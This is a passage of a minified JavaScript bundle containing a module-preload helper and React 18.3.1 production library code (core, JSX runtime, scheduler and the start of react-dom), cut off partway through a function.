(function () {
  const t = document.createElement("link").relList;
  if (t && t.supports && t.supports("modulepreload")) return;
  for (const i of document.querySelectorAll('link[rel="modulepreload"]')) r(i);
  new MutationObserver((i) => {
    for (const s of i)
      if (s.type === "childList")
        for (const o of s.addedNodes)
          o.tagName === "LINK" && o.rel === "modulepreload" && r(o);
  }).observe(document, { childList: !0, subtree: !0 });
  function n(i) {
    const s = {};
    return (
      i.integrity && (s.integrity = i.integrity),
      i.referrerPolicy && (s.referrerPolicy = i.referrerPolicy),
      i.crossOrigin === "use-credentials"
        ? (s.credentials = "include")
        : i.crossOrigin === "anonymous"
          ? (s.credentials = "omit")
          : (s.credentials = "same-origin"),
      s
    );
  }
  function r(i) {
    if (i.ep) return;
    i.ep = !0;
    const s = n(i);
    fetch(i.href, s);
  }
})();
function Ed(e) {
  return e && e.__esModule && Object.prototype.hasOwnProperty.call(e, "default")
    ? e.default
    : e;
}
var Ya = { exports: {} },
  Ll = {},
  Ka = { exports: {} },
  I = {};
/**
 * @license React
 * react.production.min.js
 *
 * Copyright (c) Facebook, Inc. and its affiliates.
 *
 * This source code is licensed under the MIT license found in the
 * LICENSE file in the root directory of this source tree.
 */ var hr = Symbol.for("react.element"),
  Ld = Symbol.for("react.portal"),
  Pd = Symbol.for("react.fragment"),
  Rd = Symbol.for("react.strict_mode"),
  Md = Symbol.for("react.profiler"),
  Td = Symbol.for("react.provider"),
  $d = Symbol.for("react.context"),
  Id = Symbol.for("react.forward_ref"),
  Bd = Symbol.for("react.suspense"),
  zd = Symbol.for("react.memo"),
  Fd = Symbol.for("react.lazy"),
  Eo = Symbol.iterator;
function Ad(e) {
  return e === null || typeof e != "object"
    ? null
    : ((e = (Eo && e[Eo]) || e["@@iterator"]),
      typeof e == "function" ? e : null);
}
var Xa = {
    isMounted: function () {
      return !1;
    },
    enqueueForceUpdate: function () {},
    enqueueReplaceState: function () {},
    enqueueSetState: function () {},
  },
  Ga = Object.assign,
  Ja = {};
function wn(e, t, n) {
  ((this.props = e),
    (this.context = t),
    (this.refs = Ja),
    (this.updater = n || Xa));
}
wn.prototype.isReactComponent = {};
wn.prototype.setState = function (e, t) {
  if (typeof e != "object" && typeof e != "function" && e != null)
    throw Error(
      "setState(...): takes an object of state variables to update or a function which returns an object of state variables.",
    );
  this.updater.enqueueSetState(this, e, t, "setState");
};
wn.prototype.forceUpdate = function (e) {
  this.updater.enqueueForceUpdate(this, e, "forceUpdate");
};
function Za() {}
Za.prototype = wn.prototype;
function Ns(e, t, n) {
  ((this.props = e),
    (this.context = t),
    (this.refs = Ja),
    (this.updater = n || Xa));
}
var Ss = (Ns.prototype = new Za());
Ss.constructor = Ns;
Ga(Ss, wn.prototype);
Ss.isPureReactComponent = !0;
var Lo = Array.isArray,
  eu = Object.prototype.hasOwnProperty,
  Cs = { current: null },
  tu = { key: !0, ref: !0, __self: !0, __source: !0 };
function nu(e, t, n) {
  var r,
    i = {},
    s = null,
    o = null;
  if (t != null)
    for (r in (t.ref !== void 0 && (o = t.ref),
    t.key !== void 0 && (s = "" + t.key),
    t))
      eu.call(t, r) && !tu.hasOwnProperty(r) && (i[r] = t[r]);
  var a = arguments.length - 2;
  if (a === 1) i.children = n;
  else if (1 < a) {
    for (var u = Array(a), c = 0; c < a; c++) u[c] = arguments[c + 2];
    i.children = u;
  }
  if (e && e.defaultProps)
    for (r in ((a = e.defaultProps), a)) i[r] === void 0 && (i[r] = a[r]);
  return {
    $$typeof: hr,
    type: e,
    key: s,
    ref: o,
    props: i,
    _owner: Cs.current,
  };
}
function Dd(e, t) {
  return {
    $$typeof: hr,
    type: e.type,
    key: t,
    ref: e.ref,
    props: e.props,
    _owner: e._owner,
  };
}
function _s(e) {
  return typeof e == "object" && e !== null && e.$$typeof === hr;
}
function Od(e) {
  var t = { "=": "=0", ":": "=2" };
  return (
    "$" +
    e.replace(/[=:]/g, function (n) {
      return t[n];
    })
  );
}
var Po = /\/+/g;
function Xl(e, t) {
  return typeof e == "object" && e !== null && e.key != null
    ? Od("" + e.key)
    : t.toString(36);
}
function Wr(e, t, n, r, i) {
  var s = typeof e;
  (s === "undefined" || s === "boolean") && (e = null);
  var o = !1;
  if (e === null) o = !0;
  else
    switch (s) {
      case "string":
      case "number":
        o = !0;
        break;
      case "object":
        switch (e.$$typeof) {
          case hr:
          case Ld:
            o = !0;
        }
    }
  if (o)
    return (
      (o = e),
      (i = i(o)),
      (e = r === "" ? "." + Xl(o, 0) : r),
      Lo(i)
        ? ((n = ""),
          e != null && (n = e.replace(Po, "$&/") + "/"),
          Wr(i, t, n, "", function (c) {
            return c;
          }))
        : i != null &&
          (_s(i) &&
            (i = Dd(
              i,
              n +
                (!i.key || (o && o.key === i.key)
                  ? ""
                  : ("" + i.key).replace(Po, "$&/") + "/") +
                e,
            )),
          t.push(i)),
      1
    );
  if (((o = 0), (r = r === "" ? "." : r + ":"), Lo(e)))
    for (var a = 0; a < e.length; a++) {
      s = e[a];
      var u = r + Xl(s, a);
      o += Wr(s, t, n, u, i);
    }
  else if (((u = Ad(e)), typeof u == "function"))
    for (e = u.call(e), a = 0; !(s = e.next()).done; )
      ((s = s.value), (u = r + Xl(s, a++)), (o += Wr(s, t, n, u, i)));
  else if (s === "object")
    throw (
      (t = String(e)),
      Error(
        "Objects are not valid as a React child (found: " +
          (t === "[object Object]"
            ? "object with keys {" + Object.keys(e).join(", ") + "}"
            : t) +
          "). If you meant to render a collection of children, use an array instead.",
      )
    );
  return o;
}
function kr(e, t, n) {
  if (e == null) return e;
  var r = [],
    i = 0;
  return (
    Wr(e, r, "", "", function (s) {
      return t.call(n, s, i++);
    }),
    r
  );
}
function Wd(e) {
  if (e._status === -1) {
    var t = e._result;
    ((t = t()),
      t.then(
        function (n) {
          (e._status === 0 || e._status === -1) &&
            ((e._status = 1), (e._result = n));
        },
        function (n) {
          (e._status === 0 || e._status === -1) &&
            ((e._status = 2), (e._result = n));
        },
      ),
      e._status === -1 && ((e._status = 0), (e._result = t)));
  }
  if (e._status === 1) return e._result.default;
  throw e._result;
}
var he = { current: null },
  br = { transition: null },
  bd = {
    ReactCurrentDispatcher: he,
    ReactCurrentBatchConfig: br,
    ReactCurrentOwner: Cs,
  };
function ru() {
  throw Error("act(...) is not supported in production builds of React.");
}
I.Children = {
  map: kr,
  forEach: function (e, t, n) {
    kr(
      e,
      function () {
        t.apply(this, arguments);
      },
      n,
    );
  },
  count: function (e) {
    var t = 0;
    return (
      kr(e, function () {
        t++;
      }),
      t
    );
  },
  toArray: function (e) {
    return (
      kr(e, function (t) {
        return t;
      }) || []
    );
  },
  only: function (e) {
    if (!_s(e))
      throw Error(
        "React.Children.only expected to receive a single React element child.",
      );
    return e;
  },
};
I.Component = wn;
I.Fragment = Pd;
I.Profiler = Md;
I.PureComponent = Ns;
I.StrictMode = Rd;
I.Suspense = Bd;
I.__SECRET_INTERNALS_DO_NOT_USE_OR_YOU_WILL_BE_FIRED = bd;
I.act = ru;
I.cloneElement = function (e, t, n) {
  if (e == null)
    throw Error(
      "React.cloneElement(...): The argument must be a React element, but you passed " +
        e +
        ".",
    );
  var r = Ga({}, e.props),
    i = e.key,
    s = e.ref,
    o = e._owner;
  if (t != null) {
    if (
      (t.ref !== void 0 && ((s = t.ref), (o = Cs.current)),
      t.key !== void 0 && (i = "" + t.key),
      e.type && e.type.defaultProps)
    )
      var a = e.type.defaultProps;
    for (u in t)
      eu.call(t, u) &&
        !tu.hasOwnProperty(u) &&
        (r[u] = t[u] === void 0 && a !== void 0 ? a[u] : t[u]);
  }
  var u = arguments.length - 2;
  if (u === 1) r.children = n;
  else if (1 < u) {
    a = Array(u);
    for (var c = 0; c < u; c++) a[c] = arguments[c + 2];
    r.children = a;
  }
  return { $$typeof: hr, type: e.type, key: i, ref: s, props: r, _owner: o };
};
I.createContext = function (e) {
  return (
    (e = {
      $$typeof: $d,
      _currentValue: e,
      _currentValue2: e,
      _threadCount: 0,
      Provider: null,
      Consumer: null,
      _defaultValue: null,
      _globalName: null,
    }),
    (e.Provider = { $$typeof: Td, _context: e }),
    (e.Consumer = e)
  );
};
I.createElement = nu;
I.createFactory = function (e) {
  var t = nu.bind(null, e);
  return ((t.type = e), t);
};
I.createRef = function () {
  return { current: null };
};
I.forwardRef = function (e) {
  return { $$typeof: Id, render: e };
};
I.isValidElement = _s;
I.lazy = function (e) {
  return { $$typeof: Fd, _payload: { _status: -1, _result: e }, _init: Wd };
};
I.memo = function (e, t) {
  return { $$typeof: zd, type: e, compare: t === void 0 ? null : t };
};
I.startTransition = function (e) {
  var t = br.transition;
  br.transition = {};
  try {
    e();
  } finally {
    br.transition = t;
  }
};
I.unstable_act = ru;
I.useCallback = function (e, t) {
  return he.current.useCallback(e, t);
};
I.useContext = function (e) {
  return he.current.useContext(e);
};
I.useDebugValue = function () {};
I.useDeferredValue = function (e) {
  return he.current.useDeferredValue(e);
};
I.useEffect = function (e, t) {
  return he.current.useEffect(e, t);
};
I.useId = function () {
  return he.current.useId();
};
I.useImperativeHandle = function (e, t, n) {
  return he.current.useImperativeHandle(e, t, n);
};
I.useInsertionEffect = function (e, t) {
  return he.current.useInsertionEffect(e, t);
};
I.useLayoutEffect = function (e, t) {
  return he.current.useLayoutEffect(e, t);
};
I.useMemo = function (e, t) {
  return he.current.useMemo(e, t);
};
I.useReducer = function (e, t, n) {
  return he.current.useReducer(e, t, n);
};
I.useRef = function (e) {
  return he.current.useRef(e);
};
I.useState = function (e) {
  return he.current.useState(e);
};
I.useSyncExternalStore = function (e, t, n) {
  return he.current.useSyncExternalStore(e, t, n);
};
I.useTransition = function () {
  return he.current.useTransition();
};
I.version = "18.3.1";
Ka.exports = I;
var x = Ka.exports;
const Ud = Ed(x);
/**
 * @license React
 * react-jsx-runtime.production.min.js
 *
 * Copyright (c) Facebook, Inc. and its affiliates.
 *
 * This source code is licensed under the MIT license found in the
 * LICENSE file in the root directory of this source tree.
 */ var Hd = x,
  Vd = Symbol.for("react.element"),
  Qd = Symbol.for("react.fragment"),
  qd = Object.prototype.hasOwnProperty,
  Yd = Hd.__SECRET_INTERNALS_DO_NOT_USE_OR_YOU_WILL_BE_FIRED.ReactCurrentOwner,
  Kd = { key: !0, ref: !0, __self: !0, __source: !0 };
function lu(e, t, n) {
  var r,
    i = {},
    s = null,
    o = null;
  (n !== void 0 && (s = "" + n),
    t.key !== void 0 && (s = "" + t.key),
    t.ref !== void 0 && (o = t.ref));
  for (r in t) qd.call(t, r) && !Kd.hasOwnProperty(r) && (i[r] = t[r]);
  if (e && e.defaultProps)
    for (r in ((t = e.defaultProps), t)) i[r] === void 0 && (i[r] = t[r]);
  return {
    $$typeof: Vd,
    type: e,
    key: s,
    ref: o,
    props: i,
    _owner: Yd.current,
  };
}
Ll.Fragment = Qd;
Ll.jsx = lu;
Ll.jsxs = lu;
Ya.exports = Ll;
var l = Ya.exports,
  Ei = {},
  iu = { exports: {} },
  Se = {},
  su = { exports: {} },
  ou = {};
/**
 * @license React
 * scheduler.production.min.js
 *
 * Copyright (c) Facebook, Inc. and its affiliates.
 *
 * This source code is licensed under the MIT license found in the
 * LICENSE file in the root directory of this source tree.
 */ (function (e) {
  function t(R, T) {
    var $ = R.length;
    R.push(T);
    e: for (; 0 < $; ) {
      var Y = ($ - 1) >>> 1,
        te = R[Y];
      if (0 < i(te, T)) ((R[Y] = T), (R[$] = te), ($ = Y));
      else break e;
    }
  }
  function n(R) {
    return R.length === 0 ? null : R[0];
  }
  function r(R) {
    if (R.length === 0) return null;
    var T = R[0],
      $ = R.pop();
    if ($ !== T) {
      R[0] = $;
      e: for (var Y = 0, te = R.length, jr = te >>> 1; Y < jr; ) {
        var Pt = 2 * (Y + 1) - 1,
          Kl = R[Pt],
          Rt = Pt + 1,
          wr = R[Rt];
        if (0 > i(Kl, $))
          Rt < te && 0 > i(wr, Kl)
            ? ((R[Y] = wr), (R[Rt] = $), (Y = Rt))
            : ((R[Y] = Kl), (R[Pt] = $), (Y = Pt));
        else if (Rt < te && 0 > i(wr, $)) ((R[Y] = wr), (R[Rt] = $), (Y = Rt));
        else break e;
      }
    }
    return T;
  }
  function i(R, T) {
    var $ = R.sortIndex - T.sortIndex;
    return $ !== 0 ? $ : R.id - T.id;
  }
  if (typeof performance == "object" && typeof performance.now == "function") {
    var s = performance;
    e.unstable_now = function () {
      return s.now();
    };
  } else {
    var o = Date,
      a = o.now();
    e.unstable_now = function () {
      return o.now() - a;
    };
  }
  var u = [],
    c = [],
    h = 1,
    f = null,
    v = 3,
    y = !1,
    j = !1,
    g = !1,
    k = typeof setTimeout == "function" ? setTimeout : null,
    m = typeof clearTimeout == "function" ? clearTimeout : null,
    p = typeof setImmediate < "u" ? setImmediate : null;
  typeof navigator < "u" &&
    navigator.scheduling !== void 0 &&
    navigator.scheduling.isInputPending !== void 0 &&
    navigator.scheduling.isInputPending.bind(navigator.scheduling);
  function d(R) {
    for (var T = n(c); T !== null; ) {
      if (T.callback === null) r(c);
      else if (T.startTime <= R)
        (r(c), (T.sortIndex = T.expirationTime), t(u, T));
      else break;
      T = n(c);
    }
  }
  function w(R) {
    if (((g = !1), d(R), !j))
      if (n(u) !== null) ((j = !0), ql(N));
      else {
        var T = n(c);
        T !== null && Yl(w, T.startTime - R);
      }
  }
  function N(R, T) {
    ((j = !1), g && ((g = !1), m(L), (L = -1)), (y = !0));
    var $ = v;
    try {
      for (
        d(T), f = n(u);
        f !== null && (!(f.expirationTime > T) || (R && !M()));
      ) {
        var Y = f.callback;
        if (typeof Y == "function") {
          ((f.callback = null), (v = f.priorityLevel));
          var te = Y(f.expirationTime <= T);
          ((T = e.unstable_now()),
            typeof te == "function" ? (f.callback = te) : f === n(u) && r(u),
            d(T));
        } else r(u);
        f = n(u);
      }
      if (f !== null) var jr = !0;
      else {
        var Pt = n(c);
        (Pt !== null && Yl(w, Pt.startTime - T), (jr = !1));
      }
      return jr;
    } finally {
      ((f = null), (v = $), (y = !1));
    }
  }
  var C = !1,
    _ = null,
    L = -1,
    z = 5,
    E = -1;
  function M() {
    return !(e.unstable_now() - E < z);
  }
  function X() {
    if (_ !== null) {
      var R = e.unstable_now();
      E = R;
      var T = !0;
      try {
        T = _(!0, R);
      } finally {
        T ? D() : ((C = !1), (_ = null));
      }
    } else C = !1;
  }
  var D;
  if (typeof p == "function")
    D = function () {
      p(X);
    };
  else if (typeof MessageChannel < "u") {
    var ot = new MessageChannel(),
      We = ot.port2;
    ((ot.port1.onmessage = X),
      (D = function () {
        We.postMessage(null);
      }));
  } else
    D = function () {
      k(X, 0);
    };
  function ql(R) {
    ((_ = R), C || ((C = !0), D()));
  }
  function Yl(R, T) {
    L = k(function () {
      R(e.unstable_now());
    }, T);
  }
  ((e.unstable_IdlePriority = 5),
    (e.unstable_ImmediatePriority = 1),
    (e.unstable_LowPriority = 4),
    (e.unstable_NormalPriority = 3),
    (e.unstable_Profiling = null),
    (e.unstable_UserBlockingPriority = 2),
    (e.unstable_cancelCallback = function (R) {
      R.callback = null;
    }),
    (e.unstable_continueExecution = function () {
      j || y || ((j = !0), ql(N));
    }),
    (e.unstable_forceFrameRate = function (R) {
      0 > R || 125 < R
        ? console.error(
            "forceFrameRate takes a positive int between 0 and 125, forcing frame rates higher than 125 fps is not supported",
          )
        : (z = 0 < R ? Math.floor(1e3 / R) : 5);
    }),
    (e.unstable_getCurrentPriorityLevel = function () {
      return v;
    }),
    (e.unstable_getFirstCallbackNode = function () {
      return n(u);
    }),
    (e.unstable_next = function (R) {
      switch (v) {
        case 1:
        case 2:
        case 3:
          var T = 3;
          break;
        default:
          T = v;
      }
      var $ = v;
      v = T;
      try {
        return R();
      } finally {
        v = $;
      }
    }),
    (e.unstable_pauseExecution = function () {}),
    (e.unstable_requestPaint = function () {}),
    (e.unstable_runWithPriority = function (R, T) {
      switch (R) {
        case 1:
        case 2:
        case 3:
        case 4:
        case 5:
          break;
        default:
          R = 3;
      }
      var $ = v;
      v = R;
      try {
        return T();
      } finally {
        v = $;
      }
    }),
    (e.unstable_scheduleCallback = function (R, T, $) {
      var Y = e.unstable_now();
      switch (
        (typeof $ == "object" && $ !== null
          ? (($ = $.delay), ($ = typeof $ == "number" && 0 < $ ? Y + $ : Y))
          : ($ = Y),
        R)
      ) {
        case 1:
          var te = -1;
          break;
        case 2:
          te = 250;
          break;
        case 5:
          te = 1073741823;
          break;
        case 4:
          te = 1e4;
          break;
        default:
          te = 5e3;
      }
      return (
        (te = $ + te),
        (R = {
          id: h++,
          callback: T,
          priorityLevel: R,
          startTime: $,
          expirationTime: te,
          sortIndex: -1,
        }),
        $ > Y
          ? ((R.sortIndex = $),
            t(c, R),
            n(u) === null &&
              R === n(c) &&
              (g ? (m(L), (L = -1)) : (g = !0), Yl(w, $ - Y)))
          : ((R.sortIndex = te), t(u, R), j || y || ((j = !0), ql(N))),
        R
      );
    }),
    (e.unstable_shouldYield = M),
    (e.unstable_wrapCallback = function (R) {
      var T = v;
      return function () {
        var $ = v;
        v = T;
        try {
          return R.apply(this, arguments);
        } finally {
          v = $;
        }
      };
    }));
})(ou);
su.exports = ou;
var Xd = su.exports;
/**
 * @license React
 * react-dom.production.min.js
 *
 * Copyright (c) Facebook, Inc. and its affiliates.
 *
 * This source code is licensed under the MIT license found in the
 * LICENSE file in the root directory of this source tree.
 */ var Gd = x,
  Ne = Xd;
function S(e) {
  for (
    var t = "https://reactjs.org/docs/error-decoder.html?invariant=" + e, n = 1;
    n < arguments.length;
    n++
  )
    t += "&args[]=" + encodeURIComponent(arguments[n]);
  return (
    "Minified React error #" +
    e +
    "; visit " +
    t +
    " for the full message or use the non-minified dev environment for full errors and additional helpful warnings."
  );
}
var au = new Set(),
  Kn = {};
function Ut(e, t) {
  (pn(e, t), pn(e + "Capture", t));
}
function pn(e, t) {
  for (Kn[e] = t, e = 0; e < t.length; e++) au.add(t[e]);
}
var tt = !(
    typeof window > "u" ||
    typeof window.document > "u" ||
    typeof window.document.createElement > "u"
  ),
  Li = Object.prototype.hasOwnProperty,
  Jd =
    /^[:A-Z_a-z\u00C0-\u00D6\u00D8-\u00F6\u00F8-\u02FF\u0370-\u037D\u037F-\u1FFF\u200C-\u200D\u2070-\u218F\u2C00-\u2FEF\u3001-\uD7FF\uF900-\uFDCF\uFDF0-\uFFFD][:A-Z_a-z\u00C0-\u00D6\u00D8-\u00F6\u00F8-\u02FF\u0370-\u037D\u037F-\u1FFF\u200C-\u200D\u2070-\u218F\u2C00-\u2FEF\u3001-\uD7FF\uF900-\uFDCF\uFDF0-\uFFFD\-.0-9\u00B7\u0300-\u036F\u203F-\u2040]*$/,
  Ro = {},
  Mo = {};
function Zd(e) {
  return Li.call(Mo, e)
    ? !0
    : Li.call(Ro, e)
      ? !1
      : Jd.test(e)
        ? (Mo[e] = !0)
        : ((Ro[e] = !0), !1);
}
function ef(e, t, n, r) {
  if (n !== null && n.type === 0) return !1;
  switch (typeof t) {
    case "function":
    case "symbol":
      return !0;
    case "boolean":
      return r
        ? !1
        : n !== null
          ? !n.acceptsBooleans
          : ((e = e.toLowerCase().slice(0, 5)), e !== "data-" && e !== "aria-");
    default:
      return !1;
  }
}
function tf(e, t, n, r) {
  if (t === null || typeof t > "u" || ef(e, t, n, r)) return !0;
  if (r) return !1;
  if (n !== null)
    switch (n.type) {
      case 3:
        return !t;
      case 4:
        return t === !1;
      case 5:
        return isNaN(t);
      case 6:
        return isNaN(t) || 1 > t;
    }
  return !1;
}
function pe(e, t, n, r, i, s, o) {
  ((this.acceptsBooleans = t === 2 || t === 3 || t === 4),
    (this.attributeName = r),
    (this.attributeNamespace = i),
    (this.mustUseProperty = n),
    (this.propertyName = e),
    (this.type = t),
    (this.sanitizeURL = s),
    (this.removeEmptyString = o));
}
var se = {};
"children dangerouslySetInnerHTML defaultValue defaultChecked innerHTML suppressContentEditableWarning suppressHydrationWarning style"
  .split(" ")
  .forEach(function (e) {
    se[e] = new pe(e, 0, !1, e, null, !1, !1);
  });
[
  ["acceptCharset", "accept-charset"],
  ["className", "class"],
  ["htmlFor", "for"],
  ["httpEquiv", "http-equiv"],
].forEach(function (e) {
  var t = e[0];
  se[t] = new pe(t, 1, !1, e[1], null, !1, !1);
});
["contentEditable", "draggable", "spellCheck", "value"].forEach(function (e) {
  se[e] = new pe(e, 2, !1, e.toLowerCase(), null, !1, !1);
});
[
  "autoReverse",
  "externalResourcesRequired",
  "focusable",
  "preserveAlpha",
].forEach(function (e) {
  se[e] = new pe(e, 2, !1, e, null, !1, !1);
});
"allowFullScreen async autoFocus autoPlay controls default defer disabled disablePictureInPicture disableRemotePlayback formNoValidate hidden loop noModule noValidate open playsInline readOnly required reversed scoped seamless itemScope"
  .split(" ")
  .forEach(function (e) {
    se[e] = new pe(e, 3, !1, e.toLowerCase(), null, !1, !1);
  });
["checked", "multiple", "muted", "selected"].forEach(function (e) {
  se[e] = new pe(e, 3, !0, e, null, !1, !1);
});
["capture", "download"].forEach(function (e) {
  se[e] = new pe(e, 4, !1, e, null, !1, !1);
});
["cols", "rows", "size", "span"].forEach(function (e) {
  se[e] = new pe(e, 6, !1, e, null, !1, !1);
});
["rowSpan", "start"].forEach(function (e) {
  se[e] = new pe(e, 5, !1, e.toLowerCase(), null, !1, !1);
});
var Es = /[\-:]([a-z])/g;
function Ls(e) {
  return e[1].toUpperCase();
}
"accent-height alignment-baseline arabic-form baseline-shift cap-height clip-path clip-rule color-interpolation color-interpolation-filters color-profile color-rendering dominant-baseline enable-background fill-opacity fill-rule flood-color flood-opacity font-family font-size font-size-adjust font-stretch font-style font-variant font-weight glyph-name glyph-orientation-horizontal glyph-orientation-vertical horiz-adv-x horiz-origin-x image-rendering letter-spacing lighting-color marker-end marker-mid marker-start overline-position overline-thickness paint-order panose-1 pointer-events rendering-intent shape-rendering stop-color stop-opacity strikethrough-position strikethrough-thickness stroke-dasharray stroke-dashoffset stroke-linecap stroke-linejoin stroke-miterlimit stroke-opacity stroke-width text-anchor text-decoration text-rendering underline-position underline-thickness unicode-bidi unicode-range units-per-em v-alphabetic v-hanging v-ideographic v-mathematical vector-effect vert-adv-y vert-origin-x vert-origin-y word-spacing writing-mode xmlns:xlink x-height"
  .split(" ")
  .forEach(function (e) {
    var t = e.replace(Es, Ls);
    se[t] = new pe(t, 1, !1, e, null, !1, !1);
  });
"xlink:actuate xlink:arcrole xlink:role xlink:show xlink:title xlink:type"
  .split(" ")
  .forEach(function (e) {
    var t = e.replace(Es, Ls);
    se[t] = new pe(t, 1, !1, e, "http://www.w3.org/1999/xlink", !1, !1);
  });
["xml:base", "xml:lang", "xml:space"].forEach(function (e) {
  var t = e.replace(Es, Ls);
  se[t] = new pe(t, 1, !1, e, "http://www.w3.org/XML/1998/namespace", !1, !1);
});
["tabIndex", "crossOrigin"].forEach(function (e) {
  se[e] = new pe(e, 1, !1, e.toLowerCase(), null, !1, !1);
});
se.xlinkHref = new pe(
  "xlinkHref",
  1,
  !1,
  "xlink:href",
  "http://www.w3.org/1999/xlink",
  !0,
  !1,
);
["src", "href", "action", "formAction"].forEach(function (e) {
  se[e] = new pe(e, 1, !1, e.toLowerCase(), null, !0, !0);
});
function Ps(e, t, n, r) {
  var i = se.hasOwnProperty(t) ? se[t] : null;
  (i !== null
    ? i.type !== 0
    : r ||
      !(2 < t.length) ||
      (t[0] !== "o" && t[0] !== "O") ||
      (t[1] !== "n" && t[1] !== "N")) &&
    (tf(t, n, i, r) && (n = null),
    r || i === null
      ? Zd(t) && (n === null ? e.removeAttribute(t) : e.setAttribute(t, "" + n))
      : i.mustUseProperty
        ? (e[i.propertyName] = n === null ? (i.type === 3 ? !1 : "") : n)
        : ((t = i.attributeName),
          (r = i.attributeNamespace),
          n === null
            ? e.removeAttribute(t)
            : ((i = i.type),
              (n = i === 3 || (i === 4 && n === !0) ? "" : "" + n),
              r ? e.setAttributeNS(r, t, n) : e.setAttribute(t, n))));
}
var st = Gd.__SECRET_INTERNALS_DO_NOT_USE_OR_YOU_WILL_BE_FIRED,
  Nr = Symbol.for("react.element"),
  Yt = Symbol.for("react.portal"),
  Kt = Symbol.for("react.fragment"),
  Rs = Symbol.for("react.strict_mode"),
  Pi = Symbol.for("react.profiler"),
  uu = Symbol.for("react.provider"),
  cu = Symbol.for("react.context"),
  Ms = Symbol.for("react.forward_ref"),
  Ri = Symbol.for("react.suspense"),
  Mi = Symbol.for("react.suspense_list"),
  Ts = Symbol.for("react.memo"),
  ut = Symbol.for("react.lazy"),
  du = Symbol.for("react.offscreen"),
  To = Symbol.iterator;
function En(e) {
  return e === null || typeof e != "object"
    ? null
    : ((e = (To && e[To]) || e["@@iterator"]),
      typeof e == "function" ? e : null);
}
var Q = Object.assign,
  Gl;
function zn(e) {
  if (Gl === void 0)
    try {
      throw Error();
    } catch (n) {
      var t = n.stack.trim().match(/\n( *(at )?)/);
      Gl = (t && t[1]) || "";
    }
  return (
    `
` +
    Gl +
    e
  );
}
var Jl = !1;
function Zl(e, t) {
  if (!e || Jl) return "";
  Jl = !0;
  var n = Error.prepareStackTrace;
  Error.prepareStackTrace = void 0;
  try {
    if (t)
      if (
        ((t = function () {
          throw Error();
        }),
        Object.defineProperty(t.prototype, "props", {
          set: function () {
            throw Error();
          },
        }),
        typeof Reflect == "object" && Reflect.construct)
      ) {
        try {
          Reflect.construct(t, []);
        } catch (c) {
          var r = c;
        }
        Reflect.construct(e, [], t);
      } else {
        try {
          t.call();
        } catch (c) {
          r = c;
        }
        e.call(t.prototype);
      }
    else {
      try {
        throw Error();
      } catch (c) {
        r = c;
      }
      e();
    }
  } catch (c) {
    if (c && r && typeof c.stack == "string") {
      for (
        var i = c.stack.split(`
`),
          s = r.stack.split(`
`),
          o = i.length - 1,
          a = s.length - 1;
        1 <= o && 0 <= a && i[o] !== s[a];
      )
        a--;
      for (; 1 <= o && 0 <= a; o--, a--)
        if (i[o] !== s[a]) {
          if (o !== 1 || a !== 1)
            do
              if ((o--, a--, 0 > a || i[o] !== s[a])) {
                var u =
                  `
` + i[o].replace(" at new ", " at ");
                return (
                  e.displayName &&
                    u.includes("<anonymous>") &&
                    (u = u.replace("<anonymous>", e.displayName)),
                  u
                );
              }
            while (1 <= o && 0 <= a);
          break;
        }
    }
  } finally {
    ((Jl = !1), (Error.prepareStackTrace = n));
  }
  return (e = e ? e.displayName || e.name : "") ? zn(e) : "";
}
function nf(e) {
  switch (e.tag) {
    case 5:
      return zn(e.type);
    case 16:
      return zn("Lazy");
    case 13:
      return zn("Suspense");
    case 19:
      return zn("SuspenseList");
    case 0:
    case 2:
    case 15:
      return ((e = Zl(e.type, !1)), e);
    case 11:
      return ((e = Zl(e.type.render, !1)), e);
    case 1:
      return ((e = Zl(e.type, !0)), e);
    default:
      return "";
  }
}
function Ti(e) {
  if (e == null) return null;
  if (typeof e == "function") return e.displayName || e.name || null;
  if (typeof e == "string") return e;
  switch (e) {
    case Kt:
      return "Fragment";
    case Yt:
      return "Portal";
    case Pi:
      return "Profiler";
    case Rs:
      return "StrictMode";
    case Ri:
      return "Suspense";
    case Mi:
      return "SuspenseList";
  }
  if (typeof e == "object")
    switch (e.$$typeof) {
      case cu:
        return (e.displayName || "Context") + ".Consumer";
      case uu:
        return (e._context.displayName || "Context") + ".Provider";
      case Ms:
        var t = e.render;
        return (
          (e = e.displayName),
          e ||
            ((e = t.displayName || t.name || ""),
            (e = e !== "" ? "ForwardRef(" + e + ")" : "ForwardRef")),
          e
        );
      case Ts:
        return (
          (t = e.displayName || null),
          t !== null ? t : Ti(e.type) || "Memo"
        );
      case ut:
        ((t = e._payload), (e = e._init));
        try {
          return Ti(e(t));
        } catch {}
    }
  return null;
}
function rf(e) {
  var t = e.type;
  switch (e.tag) {
    case 24:
      return "Cache";
    case 9:
      return (t.displayName || "Context") + ".Consumer";
    case 10:
      return (t._context.displayName || "Context") + ".Provider";
    case 18:
      return "DehydratedFragment";
    case 11:
      return (
        (e = t.render),
        (e = e.displayName || e.name || ""),
        t.displayName || (e !== "" ? "ForwardRef(" + e + ")" : "ForwardRef")
      );
    case 7:
      return "Fragment";
    case 5:
      return t;
    case 4:
      return "Portal";
    case 3:
      return "Root";
    case 6:
      return "Text";
    case 16:
      return Ti(t);
    case 8:
      return t === Rs ? "StrictMode" : "Mode";
    case 22:
      return "Offscreen";
    case 12:
      return "Profiler";
    case 21:
      return "Scope";
    case 13:
      return "Suspense";
    case 19:
      return "SuspenseList";
    case 25:
      return "TracingMarker";
    case 1:
    case 0:
    case 17:
    case 2:
    case 14:
    case 15:
      if (typeof t == "function") return t.displayName || t.name || null;
      if (typeof t == "string") return t;
  }
  return null;
}
function Nt(e) {
  switch (typeof e) {
    case "boolean":
    case "number":
    case "string":
    case "undefined":
      return e;
    case "object":
      return e;
    default:
      return "";
  }
}
function fu(e) {
  var t = e.type;
  return (
    (e = e.nodeName) &&
    e.toLowerCase() === "input" &&
    (t === "checkbox" || t === "radio")
  );
}
function lf(e) {
  var t = fu(e) ? "checked" : "value",
    n = Object.getOwnPropertyDescriptor(e.constructor.prototype, t),
    r = "" + e[t];
  if (
    !e.hasOwnProperty(t) &&
    typeof n < "u" &&
    typeof n.get == "function" &&
    typeof n.set == "function"
  ) {
    var i = n.get,
      s = n.set;
    return (
      Object.defineProperty(e, t, {
        configurable: !0,
        get: function () {
          return i.call(this);
        },
        set: function (o) {
          ((r = "" + o), s.call(this, o));
        },
      }),
      Object.defineProperty(e, t, { enumerable: n.enumerable }),
      {
        getValue: function () {
          return r;
        },
        setValue: function (o) {
          r = "" + o;
        },
        stopTracking: function () {
          ((e._valueTracker = null), delete e[t]);
        },
      }
    );
  }
}
function Sr(e) {
  e._valueTracker || (e._valueTracker = lf(e));
}
function hu(e) {
  if (!e) return !1;
